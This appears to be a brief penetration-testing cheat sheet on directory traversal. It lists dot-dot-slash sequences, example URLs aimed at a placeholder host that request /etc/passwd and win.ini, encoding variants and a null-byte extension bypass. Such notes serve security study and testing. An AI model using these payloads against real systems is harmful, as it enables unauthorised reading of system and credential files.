# Directory Traversal

- Accessing other files and directories outside of the web root
- dot-dot-slash ../ sequences
  - On windows ../ and ..\ are valid sequences
- Absolute file paths 
  - file=/etc/passwd
- Find a dynamic parameter that fetches files

http://blah.com/?file=report.pdf

http://blah.com/?file=../../../../etc/passwd 

http://blah.com/?file=..\\\..\\..\Windows\win.ini 

```
../
..\
..\/
```

- Try different encodings
  - URL
  - Double URL
  - Unicode
  - UTF-8

- Might have to use a null byte to validate a file extension

http://blah.com/?file=../../../../etc/passwd%00.pdf